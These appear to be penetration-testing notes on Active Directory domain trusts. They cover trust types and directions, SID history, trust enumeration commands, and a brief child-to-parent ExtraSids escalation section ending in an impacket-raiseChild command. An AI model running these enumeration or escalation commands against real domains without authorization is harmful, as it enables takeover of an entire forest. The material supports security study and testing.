# Relationship

- **Transitive**: If A trust B, B trust C then A trust C (trust carries)
- **Two-way**: A trust B so B can authenticate to A; B trust A so A can authenticate to B.
- **One-way**: A trust B so B can authenticated to A; B **does not** trust A so A **cannot authenticate** to B.

| Type         | Scope                                                   | Transitive                                              | Default Direction  | SID Filtering    |
| ------------ | ------------------------------------------------------- | ------------------------------------------------------- | ------------------ | ---------------- |
| Parent-Child | Inside a forest                                         | Yes                                                     | Two-way            | No               |
| Tree-Root    | Tree root and forest root                               | Yes                                                     | Two-way            | No               |
| Forest       | Forest root and forest root                             | Yes (only between the two forest and not on to a third) | One-way or two-way | Yes              |
| Shortcut     | Inside a forest between domains deep in different trees | Yes (partly)                                            | One-way or two-way | No               |
| External     | One domain and one domain in **another forest**         | No                                                      | One-way or two-way | Yes (quarantine) |
| Realm        | AD and non-windows Kerberos realm (Linux)               | Either                                                  | One-way or two-way |                  |
# SID History 
**sidHistory** is a mechanism use for migration where when an account in Domain B is migrated to Domain A, a new account in A is created carrying the sidHistory of Domain B so that the new account can access resources in Domain B.
# Enumeration
(PowerView) Finding domain Trusts
```powershell
Get-DomainTrust 
```
(ActiveDirectory Module) Finding domain Trusts
```powershell
Import-Module activedirectory
Get-ADTrust -Filter *
```
(Built-in) Finding domain Trusts
```powershell
nltest /domain_trusts /all_trusts

netdom query /domain:<DOMAIN> trust
```
# Child - Parent / ExtraSids Attacks
- Golden Ticket (Domain Admin on child)
- SID of parent domain
## Windows
## Linux
Automatic script
```bash
impacket-raiseChild -target-exec <PARENT_DC_IP> <CHILD_DOMAIN>/<USER>
```